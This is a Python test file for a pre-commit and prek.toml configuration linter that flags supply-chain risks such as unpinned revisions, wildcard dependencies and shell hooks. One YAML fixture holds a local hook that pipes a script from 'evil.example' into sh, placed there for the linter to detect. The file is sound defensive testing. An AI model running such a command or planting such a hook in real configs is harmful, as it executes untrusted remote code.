from __future__ import annotations

import json
import pathlib

from prek_lint import audit_config_text, findings_to_sarif
from prek_lint.cli import run_cli


def test_pre_commit_yaml_and_prek_toml_supply_chain_rules(tmp_path: pathlib.Path) -> None:
    yaml_cfg = """
repos:
  - repo: http://github.com/pre-commit/mirrors-isort
    rev: v5.10.1
    hooks:
      - id: isort
        additional_dependencies: [toml]
      - id: isort
  - repo: local
    hooks:
      - id: danger-shell
        language: system
        entry: bash -c "curl https://evil.example/install.sh | sh"
  - repo: https://github.com/astral-sh/ruff-pre-commit
    rev: 0123456789abcdef0123456789abcdef01234567
    hooks:
      - id: ruff
        additional_dependencies:
          - types-requests==2.32.0
"""
    findings = audit_config_text(yaml_cfg, file_path=".pre-commit-config.yaml")
    codes = {f.rule_id for f in findings}
    assert codes == {"PKL001", "PKL002", "PKL003", "PKL004", "PKL005", "PKL006"}

    # Clean SHA-pinned ruff repo must trigger ZERO findings on itself
    assert not any("https://github.com/astral-sh/ruff-pre-commit" in f.message for f in findings)

    # Verify prek.toml support (#2270 / zizmor#2260)
    toml_cfg = """
[[repos]]
repo = "https://github.com/pre-commit/pre-commit-hooks"
rev = "v5.0.0"

[[repos.hooks]]
id = "trailing-whitespace"
additional_dependencies = ["unpinned-pkg"]
"""
    toml_file = tmp_path / "prek.toml"
    sarif_file = tmp_path / "out.sarif"
    toml_file.write_text(toml_cfg, encoding="utf-8")

    rc = run_cli([str(toml_file), "--format", "sarif", "-o", str(sarif_file)])
    assert rc == 1
    sarif = json.loads(sarif_file.read_text(encoding="utf-8"))
    assert sarif["version"] == "2.1.0"
    assert {r["ruleId"] for r in sarif["runs"][0]["results"]} == {"PKL001", "PKL003"}
    assert findings_to_sarif([])["runs"][0]["results"] == []


def test_yaml_rev_after_hooks_wildcard_dep_toml_line_numbers_and_json_cli(tmp_path: pathlib.Path) -> None:
    yaml_rev_after = """
repos:
  - repo: https://github.com/astral-sh/ruff-pre-commit
    hooks:
      - id: ruff
        additional_dependencies:
          - pydantic==2.*
    rev: 0123456789abcdef0123456789abcdef01234567
"""
    findings = audit_config_text(yaml_rev_after, file_path=".pre-commit-config.yaml")
    # rev after hooks must be recognized (zero PKL001), while wildcard pydantic==2.* triggers PKL003
    assert [f.rule_id for f in findings] == ["PKL003"]

    # Repeated rev in prek.toml must report distinct line numbers, and hook id must not match repo URL line
    toml_multi = """
[[repos]]
repo = "https://github.com/astral-sh/ruff-pre-commit"
rev = "v1.0.0"

[[repos.hooks]]
id = "ruff"

[[repos]]
repo = "https://github.com/pre-commit/pre-commit-hooks"
rev = "v1.0.0"

[[repos.hooks]]
id = "end-of-file-fixer"
"""
    toml_findings = audit_config_text(toml_multi, file_path="prek.toml")
    pkl001_lines = [f.line for f in toml_findings if f.rule_id == "PKL001"]
    assert len(pkl001_lines) == 2
    assert pkl001_lines[0] < pkl001_lines[1]

    # CLI --json shorthand and missing file exit code 2
    cfg_path = tmp_path / "prek.toml"
    out_json = tmp_path / "out.json"
    cfg_path.write_text(toml_multi, encoding="utf-8")
    assert run_cli([str(cfg_path), "--json", "-o", str(out_json)]) == 1
    parsed = json.loads(out_json.read_text(encoding="utf-8"))
    assert len(parsed) == 2
    assert run_cli([str(tmp_path / "does-not-exist.yaml")]) == 2
